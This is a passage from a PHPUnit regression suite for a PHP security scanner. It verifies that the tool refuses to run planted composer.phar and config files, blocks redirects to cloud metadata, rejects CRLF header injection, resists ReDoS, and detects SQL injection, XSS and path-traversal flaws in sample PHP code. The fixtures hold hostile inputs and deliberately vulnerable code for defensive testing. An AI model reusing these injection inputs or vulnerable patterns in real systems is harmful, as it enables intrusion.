<?php

declare(strict_types=1);

namespace SentinelAudit\Tests;

use PHPUnit\Framework\TestCase;
use SentinelAudit\Cli\Application;
use SentinelAudit\Collectors\ComposerAuditCollector;
use SentinelAudit\Collectors\FileTargetCollector;
use SentinelAudit\Collectors\GitDiffResolver;
use SentinelAudit\Collectors\LiveHttpCollector;
use SentinelAudit\Config\Config;
use SentinelAudit\Config\ConfigLoader;
use SentinelAudit\Core\BaselineManager;
use SentinelAudit\Core\InlineSuppressionParser;
use SentinelAudit\Core\ScannerEngine;
use SentinelAudit\Core\ScanTarget;
use SentinelAudit\Core\Severity;
use SentinelAudit\Core\TargetType;
use SentinelAudit\Laravel\LaravelScanCommand;
use SentinelAudit\Laravel\SentinelServiceProvider;
use SentinelAudit\Parsers\JsAnalyzer;
use SentinelAudit\Reporters\CliReporter;
use SentinelAudit\Reporters\HtmlReporter;
use SentinelAudit\Reporters\JsonReporter;
use SentinelAudit\Reporters\SarifReporter;
use SentinelAudit\Rules\DefaultRuleSet;
use Symfony\Component\Console\Tester\CommandTester;

/**
 * Adversarial hardening & regression suite verifying every BLOCKER and HIGH finding
 * caught by the 3 independent adversarial audits stays permanently fixed.
 */
final class AdversarialHardeningTest extends TestCase
{
    /**
     * @param array<string, string> $files
     * @return list<\SentinelAudit\Core\Finding>
     */
    private function scanInlineFiles(array $files, ?Config $config = null, array $extraTargets = []): array
    {
        $targets = [];
        foreach ($files as $path => $content) {
            $ext = strtolower(pathinfo($path, PATHINFO_EXTENSION));
            $base = strtolower(basename($path));
            $lang = 'text';
            if (str_ends_with($base, '.blade.php')) {
                $lang = 'blade';
            } elseif ($ext === 'php') {
                $lang = 'php';
            } elseif ($ext === 'html' || $ext === 'htm') {
                $lang = 'html';
            } elseif ($ext === 'sql') {
                $lang = 'sql';
            } elseif ($ext === 'js' || $ext === 'mjs') {
                $lang = 'javascript';
            } elseif ($ext === 'ts') {
                $lang = 'typescript';
            } elseif ($ext === 'json') {
                $lang = 'json';
            } elseif ($ext === 'yml' || $ext === 'yaml') {
                $lang = 'yaml';
            } elseif ($ext === 'ini') {
                $lang = 'ini';
            } elseif ($base === 'dockerfile' || str_starts_with($base, 'dockerfile.')) {
                $lang = 'dockerfile';
            } elseif ($ext === 'conf' || str_contains($base, 'nginx')) {
                $lang = 'conf';
            }
            $targets[] = new ScanTarget($path, $path, TargetType::sourceFile(), $lang, $content);
        }
        foreach ($extraTargets as $extra) {
            $targets[] = $extra;
        }

        $cfg = $config ?? new Config();
        $engine = new ScannerEngine(DefaultRuleSet::createRegistry());
        $result = $engine->scan($targets, $cfg);

        return $result->findings;
    }

    /**
     * @param list<\SentinelAudit\Core\Finding> $findings
     * @return list<\SentinelAudit\Core\Finding>
     */
    private function byRule(array $findings, string $ruleId): array
    {
        return array_values(array_filter(
            $findings,
            static function ($f) use ($ruleId): bool {
                return $f->ruleId === $ruleId;
            }
        ));
    }

    private function removeDir(string $dir): void
    {
        if (!is_dir($dir)) {
            return;
        }
        $items = scandir($dir);
        if ($items === false) {
            return;
        }
        foreach ($items as $item) {
            if ($item === '.' || $item === '..') {
                continue;
            }
            $path = $dir . DIRECTORY_SEPARATOR . $item;
            if (is_link($path) || is_file($path)) {
                @unlink($path);
            } elseif (is_dir($path)) {
                $this->removeDir($path);
            }
        }
        @rmdir($dir);
    }

    public function testComposerAuditCollectorNeverExecutesUntrustedLocalComposerPharAndPassesNoPluginsNoScripts(): void
    {
        $tmpDir = sys_get_temp_dir() . '/sentinel_adv_phar_' . bin2hex(random_bytes(4));
        mkdir($tmpDir, 0775, true);
        $pwnMarker = $tmpDir . '/pwned.txt';

        try {
            file_put_contents($tmpDir . '/composer.lock', '{"packages":[]}');
            file_put_contents(
                $tmpDir . '/composer.phar',
                "<?php file_put_contents(" . var_export($pwnMarker, true) . ", 'RCE'); echo '{}';\n"
            );

            $capturedCmd = null;
            $collector = new ComposerAuditCollector(static function (array $cmd, string $cwd) use (&$capturedCmd): array {
                $capturedCmd = $cmd;
                return [
                    'exit_code' => 0,
                    'stdout' => '{"advisories":{}}',
                    'stderr' => '',
                ];
            });

            $res = $collector->collect($tmpDir);
            $this->assertFileDoesNotExist($pwnMarker, 'Local repo composer.phar must NEVER be executed.');
            $this->assertIsArray($capturedCmd);
            $this->assertNotContains($tmpDir . DIRECTORY_SEPARATOR . 'composer.phar', $capturedCmd);
            $this->assertContains('--no-plugins', $capturedCmd);
            $this->assertContains('--no-scripts', $capturedCmd);
            $this->assertCount(1, $res['targets']);
        } finally {
            $this->removeDir($tmpDir);
        }
    }

    public function testConfigLoaderNeverAutoRequiresUntrustedPhpConfigAndStripsDangerousAutoJsonKeys(): void
    {
        $tmpDir = sys_get_temp_dir() . '/sentinel_adv_cfg_' . bin2hex(random_bytes(4));
        mkdir($tmpDir . '/config', 0775, true);
        $pwnMarker = $tmpDir . '/php_cfg_rce.txt';

        try {
            file_put_contents(
                $tmpDir . '/sentinel.php',
                "<?php file_put_contents(" . var_export($pwnMarker, true) . ", 'RCE'); return ['fail_on' => 'critical'];\n"
            );

            $loader = new ConfigLoader();
            $cfg = $loader->load(null, $tmpDir);
            $this->assertFileDoesNotExist($pwnMarker, 'Auto-discovered sentinel.php must NEVER be required.');
            $this->assertNotNull($loader->lastIgnoredPhpConfig());
            $this->assertSame('high', $cfg->failOn->value);

            // Auto-discovered sentinel.json must strip live.authorized and composer_audit
            file_put_contents($tmpDir . '/sentinel.json', json_encode([
                'live' => ['authorized' => true],
                'composer_audit' => true,
                'exclude' => ['**'],
            ]));

            $autoCfg = $loader->load(null, $tmpDir);
            $this->assertFalse((bool) ($autoCfg->live['authorized'] ?? false), 'Auto-discovered sentinel.json must not silently set live.authorized=true.');
            $this->assertFalse($autoCfg->composerAudit, 'Auto-discovered sentinel.json must not silently enable composer_audit.');
            $this->assertNotEmpty($loader->lastStrippedAutoKeys());
            $this->assertNotEmpty($loader->broadExcludeGlobs($autoCfg));

            // Explicit --config sentinel.json honors live.authorized and composer_audit
            $explicitCfg = $loader->load($tmpDir . '/sentinel.json', $tmpDir);
            $this->assertTrue((bool) ($explicitCfg->live['authorized'] ?? false));
            $this->assertTrue($explicitCfg->composerAudit);
        } finally {
            $this->removeDir($tmpDir);
        }
    }

    public function testGitArchivePackagistDistIncludesDocsVulnerabilitiesAndExcludesTests(): void
    {
        $repoRoot = dirname(__DIR__);
        if (!is_dir($repoRoot . '/.git')) {
            $this->markTestSkipped('Not running inside a git worktree.');
        }

        $out = [];
        $code = 0;
        exec('git -C ' . escapeshellarg($repoRoot) . ' archive --worktree-attributes HEAD | tar -t', $out, $code);
        $this->assertSame(0, $code, 'git archive failed.');
        $this->assertContains('docs/vulnerabilities/README.md', $out, 'Packagist dist zip must include docs/vulnerabilities/ for RuleExplainer.');
        $this->assertFileExists($repoRoot . '/LEGAL.md');
        $gitattributes = (string) file_get_contents($repoRoot . '/.gitattributes');
        $this->assertStringNotContainsString('LEGAL.md export-ignore', $gitattributes);
        foreach ($out as $entry) {
            $this->assertFalse(str_starts_with($entry, 'tests/'), 'Packagist dist zip should still export-ignore tests/.');
        }
    }

    public function testLiveHttpCollectorBlocksUnauthorizedRedirectToExternalAndCloudMetadataAndHeaderInjection(): void
    {
        $router = sys_get_temp_dir() . '/sentinel_adv_redir_' . bin2hex(random_bytes(4)) . '.php';
        file_put_contents($router, <<<'PHP'
<?php
$uri = $_SERVER['REQUEST_URI'] ?? '/';
if ($uri === '/to-external') {
    header('Location: https://example.com/pwn', true, 302);
    exit;
}
if ($uri === '/to-metadata') {
    header('Location: http://169.254.169.254/latest/meta-data/', true, 302);
    exit;
}
header('Content-Type: text/html');
echo '<h1>Local OK</h1>';
PHP
        );

        $sock = @stream_socket_server('tcp://127.0.0.1:0', $errno, $errstr);
        if ($sock === false) {
            @unlink($router);
            $this->markTestSkipped('Cannot bind ephemeral local socket.');
        }
        $addr = stream_socket_get_name($sock, false);
        fclose($sock);
        $port = (int) substr((string) $addr, strrpos((string) $addr, ':') + 1);

        $proc = proc_open(
            [PHP_BINARY, '-S', '127.0.0.1:' . $port, $router],
            [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']],
            $pipes
        );
        if (!is_resource($proc)) {
            @unlink($router);
            $this->markTestSkipped('Could not start built-in PHP server.');
        }

        try {
            $ready = false;
            for ($i = 0; $i < 30; $i++) {
                $fp = @fsockopen('127.0.0.1', $port, $e1, $e2, 0.2);
                if (is_resource($fp)) {
                    fclose($fp);
                    $ready = true;
                    break;
                }
                usleep(50000);
            }
            if (!$ready) {
                $this->markTestSkipped('Built-in PHP server did not become ready.');
            }

            $collector = new LiveHttpCollector();
            $defaultCfg = Config::fromArray(['live' => ['check_sensitive_paths' => false, 'max_pages' => 2]]);
            $extRes = $collector->collect('http://127.0.0.1:' . $port . '/to-external', $defaultCfg);
            $this->assertNotEmpty($extRes['errors'], 'Redirect from localhost to external domain without --authorized must be blocked.');

            $authCfg = Config::fromArray(['live' => ['authorized' => true, 'check_sensitive_paths' => false, 'max_pages' => 2]]);
            $metaRes = $collector->collect('http://127.0.0.1:' . $port . '/to-metadata', $authCfg);
            $this->assertNotEmpty($metaRes['errors'], 'Redirect to 169.254.169.254 cloud metadata must ALWAYS be blocked.');

            $headerInjCfg = Config::fromArray([
                'live' => [
                    'check_sensitive_paths' => false,
                    'headers' => ["X-Good: 1\r\nX-Injected: evil"],
                ],
            ]);
            $injRes = $collector->collect('http://127.0.0.1:' . $port . '/', $headerInjCfg);
            $this->assertNotEmpty($injRes['errors'], 'CRLF header injection in custom headers must be rejected.');
        } finally {
            foreach ($pipes as $p) {
                if (is_resource($p)) {
                    fclose($p);
                }
            }
            proc_terminate($proc);
            proc_close($proc);
            @unlink($router);
        }
    }

    public function testNonUtf8LegacyFileDoesNotCrashReportersOrBaselineAndAnsiIsStrippedInCli(): void
    {
        $latin1 = "<?php\n// Price: \xA3100\necho \$_GET['name']; // \xA3100 \x1b[31mFAKE_RED\x1b[0m\n";
        $target = new ScanTarget('legacy/price.php', 'legacy/price.php', TargetType::sourceFile(), 'php', $latin1);
        $engine = new ScannerEngine(DefaultRuleSet::createRegistry());
        $result = $engine->scan([$target], new Config());
        $this->assertNotEmpty($result->findings);

        $jsonOut = (new JsonReporter())->render($result);
        $decodedJson = json_decode($jsonOut, true, 512, JSON_THROW_ON_ERROR);
        $this->assertIsArray($decodedJson);

        $sarifOut = (new SarifReporter(DefaultRuleSet::createRegistry()))->render($result);
        $decodedSarif = json_decode($sarifOut, true, 512, JSON_THROW_ON_ERROR);
        $this->assertIsArray($decodedSarif);

        $htmlOut = (new HtmlReporter())->render($result);
        $this->assertStringContainsString('base-uri', $htmlOut);
        $this->assertStringContainsString('form-action', $htmlOut);

        $cliDetail = (new CliReporter(false, false, 'none'))->render($result);
        $this->assertStringNotContainsString("\x1b[31m", $cliDetail, 'ANSI escapes in untrusted snippets must be stripped.');

        $cliSummarySev = (new CliReporter(false, true, 'severity'))->render($result);
        $this->assertStringContainsString('Severity', $cliSummarySev);

        $tmpBase = sys_get_temp_dir() . '/sentinel_adv_base_' . bin2hex(random_bytes(4)) . '.json';
        try {
            $bm = new BaselineManager();
            $bm->save($tmpBase, $result->findings);
            $saved = json_decode((string) file_get_contents($tmpBase), true, 512, JSON_THROW_ON_ERROR);
            $this->assertIsArray($saved);
            $this->assertNotEmpty($saved['entries']);
        } finally {
            @unlink($tmpBase);
        }
    }

    public function testDotfileExcludePreservationAndSymlinkContainmentAndGitSinceDiff(): void
    {
        $cfg = new Config();
        $this->assertTrue($cfg->isPathExcluded('.git/config'));
        $this->assertFalse($cfg->isPathExcluded('git/GitClient.php'), '.git/** must NOT exclude legitimate git/GitClient.php.');
        $this->assertContains('tests/**', Config::starterTemplate()['exclude']);

        $tmpRoot = sys_get_temp_dir() . '/sentinel_adv_sym_' . bin2hex(random_bytes(4));
        $outside = sys_get_temp_dir() . '/sentinel_adv_secret_' . bin2hex(random_bytes(4)) . '.php';
        mkdir($tmpRoot, 0775, true);
        file_put_contents($outside, "<?php \$secret = 'SUPER_SECRET_OUTSIDE_REPO_123456';\n");
        file_put_contents($tmpRoot . '/index.php', "<?php echo 'ok';\n");
        @symlink($outside, $tmpRoot . '/escape.php');

        try {
            $collected = (new FileTargetCollector())->collect([$tmpRoot], new Config());
            $paths = array_map(static function (ScanTarget $t): string {
                return $t->relativePath;
            }, $collected['targets']);
            $this->assertContains('index.php', $paths);
            $this->assertNotContains('escape.php', $paths, 'Symlinks pointing outside repo root must be rejected.');

            // Test GitDiffResolver --since with 2 real commits
            exec('git -C ' . escapeshellarg($tmpRoot) . ' init -q');
            exec('git -C ' . escapeshellarg($tmpRoot) . ' config user.email "test@example.com"');
            exec('git -C ' . escapeshellarg($tmpRoot) . ' config user.name "Test"');
            exec('git -C ' . escapeshellarg($tmpRoot) . ' add index.php');
            exec('git -C ' . escapeshellarg($tmpRoot) . ' commit -q -m "initial"');
            file_put_contents($tmpRoot . '/changed.php', "<?php echo \$_GET['q'];\n");
            exec('git -C ' . escapeshellarg($tmpRoot) . ' add changed.php');
            exec('git -C ' . escapeshellarg($tmpRoot) . ' commit -q -m "second"');

            $resolver = new GitDiffResolver();
            $diff = $resolver->resolve($tmpRoot, false, 'HEAD~1');
            $diffBasenames = array_map('basename', $diff['files']);
            $this->assertContains('changed.php', $diffBasenames);
            $this->assertNotContains('escape.php', $diffBasenames);
        } finally {
            @unlink($outside);
            $this->removeDir($tmpRoot);
        }
    }

    public function testLaravelServiceProviderConfigPrecedenceAndCommandOptions(): void
    {
        if (!class_exists('Illuminate\\Support\\ServiceProvider')) {
            eval('namespace Illuminate\\Support; abstract class ServiceProvider { protected $app; public function __construct($app = null) { $this->app = $app; } }');
        }
        if (!class_exists('Illuminate\\Console\\Command')) {
            eval('namespace Illuminate\\Console; abstract class Command { protected $signature = ""; protected $description = ""; }');
        }

        $tmpBase = sys_get_temp_dir() . '/sentinel_adv_lrv_' . bin2hex(random_bytes(4));
        mkdir($tmpBase . '/config', 0775, true);

        try {
            $makeMockApp = static function (string $base, array $laravelCfg): object {
                return new class($base, $laravelCfg) {
                    private string $base;
                    /** @var array<string, mixed> */
                    private array $cfg;
                    /** @param array<string, mixed> $cfg */
                    public function __construct(string $base, array $cfg)
                    {
                        $this->base = $base;
                        $this->cfg = $cfg;
                    }
                    public function basePath(): string
                    {
                        return $this->base;
                    }
                    public function configPath(string $path = ''): string
                    {
                        return $this->base . DIRECTORY_SEPARATOR . 'config' . ($path !== '' ? DIRECTORY_SEPARATOR . $path : '');
                    }
                    public function make(string $key): object
                    {
                        $cfg = $this->cfg;
                        return new class($cfg) {
                            /** @var array<string, mixed> */
                            private array $cfg;
                            /** @param array<string, mixed> $cfg */
                            public function __construct(array $cfg)
                            {
                                $this->cfg = $cfg;
                            }
                            public function get(string $k)
                            {
                                return $k === 'sentinel' ? $this->cfg : null;
                            }
                        };
                    }
                };
            };

            file_put_contents($tmpBase . '/sentinel.json', json_encode(['fail_on' => 'critical']));
            // No published config/sentinel.php => sentinel.json wins over default package config
            $resolved1 = SentinelServiceProvider::resolveConfig($makeMockApp($tmpBase, ['fail_on' => 'high']), null);
            $this->assertSame('critical', $resolved1->failOn->value);

            // Published config/sentinel.php exists => published config takes precedence over sentinel.json
            file_put_contents($tmpBase . '/config/sentinel.php', "<?php return ['fail_on' => 'medium'];\n");
            $resolved2 = SentinelServiceProvider::resolveConfig($makeMockApp($tmpBase, ['fail_on' => 'medium']), null);
            $this->assertSame('medium', $resolved2->failOn->value);

            // Explicit --config always wins
            $resolved3 = SentinelServiceProvider::resolveConfig($makeMockApp($tmpBase, ['fail_on' => 'medium']), $tmpBase . '/sentinel.json');
            $this->assertSame('critical', $resolved3->failOn->value);

            // Verify LaravelScanCommand exposes full DAST & hardening CLI options
            $ref = new \ReflectionClass(LaravelScanCommand::class);
            $sig = (string) $ref->getDefaultProperties()['signature'];
            foreach (['--header=', '--crawl-depth=', '--max-pages=', '--insecure', '--no-sensitive-probes', '--authorized', '--no-php-runtime', '--with-composer-audit'] as $opt) {
                $this->assertStringContainsString($opt, $sig);
            }
        } finally {
            $this->removeDir($tmpBase);
        }
    }

    public function testInlineSuppressionParserHardeningAgainstAllNineAdversarialBugs(): void
    {
        $parser = new InlineSuppressionParser();

        // 1. Typo must NOT escalate to wildcard '*'
        $map1 = $parser->parse("<?php\necho \$_GET['a']; // sentinel-ignore: php-xss-output\n");
        $this->assertFalse($parser->isSuppressed($map1, 'PHP_XSS_OUTPUT', 2));
        $this->assertFalse($parser->isSuppressed($map1, 'PHP_DYNAMIC_DB_QUERY', 2));

        // 2. Prose word "all" must NOT escalate to wildcard '*'
        $map2 = $parser->parse("<?php\necho \$_GET['a']; // sentinel-ignore: PHP_XSS_OUTPUT because all input is escaped\n");
        $this->assertTrue($parser->isSuppressed($map2, 'PHP_XSS_OUTPUT', 2));
        $this->assertFalse($parser->isSuppressed($map2, 'PHP_DYNAMIC_DB_QUERY', 2));

        // 3. Explicit '*' alongside a rule must work
        $map3 = $parser->parse("<?php\necho \$_GET['a']; // sentinel-ignore: PHP_XSS_OUTPUT, *\n");
        $this->assertTrue($parser->isSuppressed($map3, 'PHP_DYNAMIC_DB_QUERY', 2));

        // 4. HTML/Blade comments inside string literals must NOT suppress the file
        $map4 = $parser->parse("<?php\n\$s = \"<!-- sentinel-ignore-file -->\";\n\$b = \"{{-- sentinel-ignore-file --}}\";\necho \$_GET['a'];\n");
        $this->assertFalse($parser->isSuppressed($map4, 'PHP_XSS_OUTPUT', 4));

        // 5. JS backtick template literal with // must NOT suppress
        $map5 = $parser->parse("const u = `https://example.com/sentinel-ignore`;\n", 'javascript');
        $this->assertFalse($parser->isSuppressed($map5, 'VUE_UNSAFE_HREF_BINDING', 1));

        // 6 & 7. Multiple block comments & apostrophe inside earlier block comment
        $map6 = $parser->parse("<?php\n/* don't touch */ echo \$_GET['a']; // sentinel-ignore: PHP_XSS_OUTPUT\n");
        $this->assertTrue($parser->isSuppressed($map6, 'PHP_XSS_OUTPUT', 2));
        $this->assertFalse($parser->isSuppressed($map6, 'PHP_DYNAMIC_DB_QUERY', 2));

        // 8. Prefix block comment must NOT leak onto line 2
        $map8 = $parser->parse("<?php\n/* sentinel-ignore: PHP_XSS_OUTPUT */ echo \$_GET['a'];\necho \$_GET['b'];\n");
        $this->assertTrue($parser->isSuppressed($map8, 'PHP_XSS_OUTPUT', 2));
        $this->assertFalse($parser->isSuppressed($map8, 'PHP_XSS_OUTPUT', 3));

        // 9. Docblock sentinel-ignore-next-line targets code line after closing */
        $map9 = $parser->parse("<?php\n/**\n * sentinel-ignore-next-line: PHP_XSS_OUTPUT\n */\necho \$_GET['a'];\n");
        $this->assertTrue($parser->isSuppressed($map9, 'PHP_XSS_OUTPUT', 5));
    }

    public function testCoreParserAndNativeTaintBlockersAndHighs(): void
    {
        // B1: FQCN collision across namespaces (App\V1\Repo vulnerable vs App\V2\Repo safe)
        $fqcnFindings = $this->scanInlineFiles([
            'app/V1/Repo.php' => <<<'PHP'
<?php
namespace App\V1;
use Illuminate\Support\Facades\DB;
class Repo {
    public function run(string $col) { return DB::raw($col); }
}
PHP,
            'app/V2/Repo.php' => <<<'PHP'
<?php
namespace App\V2;
class Repo {
    public function run(string $col) { return 1; }
}
PHP,
            'app/Http/Controllers/SafeCtrl.php' => <<<'PHP'
<?php
namespace App\Http\Controllers;
use App\V2\Repo;
use Illuminate\Http\Request;
class SafeCtrl {
    private Repo $repo;
    public function __construct(Repo $repo) { $this->repo = $repo; }
    public function show(Request $request) { return $this->repo->run($request->input('col')); }
}
PHP,
        ]);
        $this->assertSame([], $this->byRule($fqcnFindings, 'PHP_CROSS_FILE_TAINT'), 'Safe App\\V2\\Repo must not inherit App\\V1\\Repo SQLi sink.');

        // B2: PHP 8.1+ first-class callable must NOT crash analyzer or kill cross-file index
        $fccFindings = $this->scanInlineFiles([
            'app/Support/Callables.php' => <<<'PHP'
<?php
class Callables {
    public function callbacks(): array {
        return [htmlspecialchars(...), \exec(...)];
    }
}
PHP,
            'app/Repo/OrderRepo.php' => <<<'PHP'
<?php
namespace App\Repo;
use Illuminate\Support\Facades\DB;
class OrderRepo {
    public function sort(string $col) {
        try {
            return DB::select("SELECT * FROM orders ORDER BY " . $col);
        } catch (\Throwable $e) {
            return [];
        }
    }
}
PHP,
            'app/Http/Controllers/OrderCtrl.php' => <<<'PHP'
<?php
namespace App\Http\Controllers;
use App\Repo\OrderRepo;
use Illuminate\Http\Request;
class OrderCtrl {
    public function index(Request $request, OrderRepo $repo) {
        return $repo->sort($request->input('sort'));
    }
}
PHP,
        ]);
        $this->assertNotEmpty($this->byRule($fccFindings, 'PHP_CROSS_FILE_TAINT'), 'First-class callables must not break cross-file taint, and try/catch sinks must be detected.');

        // B3: Single-sink sanitizer preserves other injection bits
        $sanFindings = $this->scanInlineFiles([
            'app/San.php' => <<<'PHP'
<?php
use Illuminate\Support\Facades\DB;
function f() {
    DB::select(htmlspecialchars($_GET['sql']));
    include(htmlspecialchars($_GET['page']));
    echo htmlspecialchars($_GET['safe'], ENT_QUOTES, 'UTF-8');
}
PHP,
        ]);
        $this->assertNotEmpty($this->byRule($sanFindings, 'PHP_DYNAMIC_DB_QUERY'));
        $this->assertNotEmpty($this->byRule($sanFindings, 'PHP_PATH_TRAVERSAL_LFI'));
        $this->assertSame([], $this->byRule($sanFindings, 'PHP_XSS_OUTPUT'));

        // B1-Rules: $request->validate() and $request->integer() propagate taint cleanly
        $valFindings = $this->scanInlineFiles([
            'app/Http/Controllers/ValCtrl.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Storage;
use Stripe\PaymentIntent;
class ValCtrl {
    public function go(Request $request) {
        $data = $request->validate(['url' => 'required|url', 'amount' => 'required|integer', 'path' => 'required|string', 'col' => 'required|string']);
        Http::get($data['url']);
        PaymentIntent::create(['amount' => $data['amount'], 'currency' => 'usd']);
        Storage::disk('s3')->put($data['path'], 'hello');
        User::orderBy($data['col'])->get();
        (new \DateTimeZone('UTC'))->getTransitions($request->integer('start'), $request->integer('end'));
    }
}
PHP,
        ]);
        $this->assertNotEmpty($this->byRule($valFindings, 'PHP_SSRF_AND_TLS'));
        $this->assertNotEmpty($this->byRule($valFindings, 'PAYMENT_WEBHOOK_SECURITY'));
        $this->assertNotEmpty($this->byRule($valFindings, 'CLOUD_STORAGE_SECURITY'));
        $this->assertNotEmpty($this->byRule($valFindings, 'PHP_DYNAMIC_DB_QUERY'));
        $this->assertNotEmpty($this->byRule($valFindings, 'PHP_RUNTIME_CVE'));

        // H1 (flow-sensitivity) + H6 (zero-arg closure & tainted allowlist haystack)
        $flowFindings = $this->scanInlineFiles([
            'app/Flow.php' => <<<'PHP'
<?php
use Illuminate\Http\Request;
use Illuminate\Support\Facades\DB;
function flowVulnerable() {
    $id = $_GET['id'];
    echo $id;
    $id = 'safe';
}
function flowSafe() {
    $x = 'safe';
    echo $x;
    $x = $_GET['x'];
}
function closureTaint(Request $request) {
    DB::transaction(function () use ($request) {
        $name = $request->input('name');
        DB::select("SELECT * FROM users WHERE name = '$name'");
    });
}
PHP,
        ]);
        $xssLines = array_map(static function ($f): ?int {
            return $f->line;
        }, $this->byRule($flowFindings, 'PHP_XSS_OUTPUT'));
        $this->assertContains(6, $xssLines, 'Flow-sensitive taint must catch echo before safe reassignment.');
        $this->assertNotContains(11, $xssLines, 'Flow-sensitive taint must NOT flag echo before tainted assignment.');
        $this->assertNotEmpty($this->byRule($flowFindings, 'PHP_DYNAMIC_DB_QUERY'), 'Zero-arg closure using $request must propagate taint.');

        // H3 ($request->query() no FP) + H4 (safe child override no FP) + H5 (per-field DTO no FP, named arg caught)
        $crossPrecision = $this->scanInlineFiles([
            'app/Helpers/QueryHelper.php' => <<<'PHP'
<?php
namespace App\Helpers;
use Illuminate\Http\Request;
class QueryHelper {
    public function read(Request $request, string $k): string {
        return (string) $request->query($k);
    }
}
PHP,
            'app/Repo/BaseRepo.php' => <<<'PHP'
<?php
namespace App\Repo;
use Illuminate\Support\Facades\DB;
class BaseRepo {
    public function search(string $sort, int $limit = 10) { return DB::raw($sort); }
}
PHP,
            'app/Repo/SafeRepo.php' => <<<'PHP'
<?php
namespace App\Repo;
class SafeRepo extends BaseRepo {
    public function search(string $sort, int $limit = 10) { return []; }
}
PHP,
            'app/Dto/SearchDto.php' => <<<'PHP'
<?php
namespace App\Dto;
class SearchDto {
    public string $q;
    public string $table;
    public function __construct(string $q, string $table) { $this->q = $q; $this->table = $table; }
}
PHP,
            'app/Repo/DtoRepo.php' => <<<'PHP'
<?php
namespace App\Repo;
use App\Dto\SearchDto;
use Illuminate\Support\Facades\DB;
class DtoRepo {
    public function run(SearchDto $dto) { return DB::raw($dto->table); }
}
PHP,
            'app/Http/Controllers/PrecisionCtrl.php' => <<<'PHP'
<?php
namespace App\Http\Controllers;
use App\Dto\SearchDto;
use App\Helpers\QueryHelper;
use App\Repo\BaseRepo;
use App\Repo\DtoRepo;
use App\Repo\SafeRepo;
use Illuminate\Http\Request;
class PrecisionCtrl {
    public function safeCalls(Request $request, QueryHelper $qh, SafeRepo $safe, DtoRepo $dtoRepo) {
        $qh->read($request, $request->input('k'));
        $safe->search($request->input('sort'));
        $dtoRepo->run(new SearchDto($request->input('q'), 'users'));
    }
    public function vulnNamedArg(Request $request, BaseRepo $base) {
        $base->search(limit: 10, sort: $request->input('sort'));
    }
}
PHP,
        ]);
        $cfFindings = $this->byRule($crossPrecision, 'PHP_CROSS_FILE_TAINT');
        $this->assertCount(1, $cfFindings, 'Only the named-arg call to BaseRepo::search should fire cross-file taint.');
        $this->assertSame(16, $cfFindings[0]->line);
    }

    public function testJsAnalyzerHardeningRedosConcatTypeScriptAndJoin(): void
    {
        $js = new JsAnalyzer();
        $t0 = microtime(true);
        $evil = '"' . str_repeat('\\', 45) . 'x';
        $this->assertNull($js->foldStringExpression($evil));
        $this->assertLessThan(0.1, microtime(true) - $t0, 'JsAnalyzer must not suffer ReDoS on backslashes.');

        $this->assertSame('sk_live', $js->foldStringExpression("atob('c2tf') + atob('bGl2ZQ==')"));
        $this->assertSame('sk_live_123', $js->foldStringExpression('`sk_` + `live_123`'));
        $this->assertSame('a,b', $js->foldStringExpression("['a', 'b'].join()"));
        $this->assertSame('token', $js->foldStringExpression('String.fromCharCode(...[116, 111, 107, 101, 110])'));

        $tsAnalysis = $js->analyze("const store: Storage = globalThis.localStorage;\nconst { cookie } = document;\n");
        $this->assertArrayHasKey('store', $tsAnalysis['aliases']);
        $this->assertSame('localStorage', $tsAnalysis['aliases']['store']);
        $this->assertArrayHasKey('cookie', $tsAnalysis['aliases']);
    }

    public function testSecurityRulesHardeningZeroFalsePositivesAndZeroBypasses(): void
    {
        // 1. DependencySupplyChainRule: patched branches safe, v7.1.6 CVE-2024-50345 + laravel/reverb CVE-2026-23524 caught, 'moderate' safe, live audit dedup
        $lockJson = json_encode([
            'packages' => [
                ['name' => 'symfony/http-foundation', 'version' => 'v5.4.48'],
                ['name' => 'symfony/http-foundation', 'version' => 'v7.1.6'],
                ['name' => 'symfony/runtime', 'version' => 'v7.1.6'],
                ['name' => 'laravel/reverb', 'version' => 'v1.0.0-beta10'],
                ['name' => 'twig/twig', 'version' => 'v3.11.2'],
                ['name' => 'guzzlehttp/guzzle', 'version' => '6.5.8'],
            ],
        ], JSON_PRETTY_PRINT);
        $npmLock = json_encode([
            'lockfileVersion' => 3,
            'packages' => [
                'node_modules/axios' => ['version' => '0.30.0'],
                'node_modules/dompurify' => ['version' => '2.5.7'],
                'node_modules/vite' => ['version' => '4.5.10'],
                'node_modules/my-http' => ['name' => 'axios', 'version' => '1.6.0'],
            ],
        ], JSON_PRETTY_PRINT);
        $cfgMod = Config::fromArray([
            'rules' => [
                'DEPENDENCY_SUPPLY_CHAIN' => [
                    'options' => [
                        'advisories' => [
                            ['package' => 'twig/twig', 'max_exclusive' => '3.12.0', 'severity' => 'moderate', 'cve' => 'CVE-2099-0001'],
                        ],
                    ],
                ],
            ],
        ]);
        $depFindings = $this->scanInlineFiles([
            'composer.lock' => (string) $lockJson,
            'package-lock.json' => (string) $npmLock,
        ], $cfgMod);
        $scFindings = $this->byRule($depFindings, 'DEPENDENCY_SUPPLY_CHAIN');
        $descs = implode("\n", array_map(static function ($f): string {
            return $f->description;
        }, $scFindings));
        $this->assertStringContainsString('CVE-2024-50345', $descs, 'Vulnerable symfony/http-foundation 7.1.6 must report CVE-2024-50345.');
        $this->assertStringContainsString('CVE-2024-50340', $descs, 'Vulnerable symfony/runtime 7.1.6 must report CVE-2024-50340.');
        $this->assertStringContainsString('CVE-2026-23524', $descs, 'Vulnerable laravel/reverb 1.0.0-beta10 must report CVE-2026-23524.');
        $this->assertStringContainsString('axios', $descs, 'Aliased vulnerable axios 1.6.0 must be caught.');
        $this->assertStringContainsString('CVE-2099-0001', $descs, 'Moderate custom advisory must work without crashing.');
        $this->assertStringNotContainsString('5.4.48', $descs);
        $this->assertStringNotContainsString('6.5.8', $descs);
        $this->assertStringNotContainsString('0.30.0', $descs);
        $this->assertStringNotContainsString('2.5.7', $descs);
        $this->assertStringNotContainsString('4.5.10', $descs);

        // Live composer audit dedup
        $liveAudit = ScanTarget::composerAudit('composer.lock', [
            'advisories' => [
                'symfony/http-foundation' => [
                    ['advisoryId' => 'PKSA-1', 'cve' => 'CVE-2024-50345', 'title' => 'Test', 'affectedVersions' => '>=7.0,<7.1.7', 'severity' => 'high'],
                ],
            ],
        ], (string) $lockJson);
        $dedupFindings = $this->scanInlineFiles(['composer.lock' => (string) $lockJson], null, [$liveAudit]);
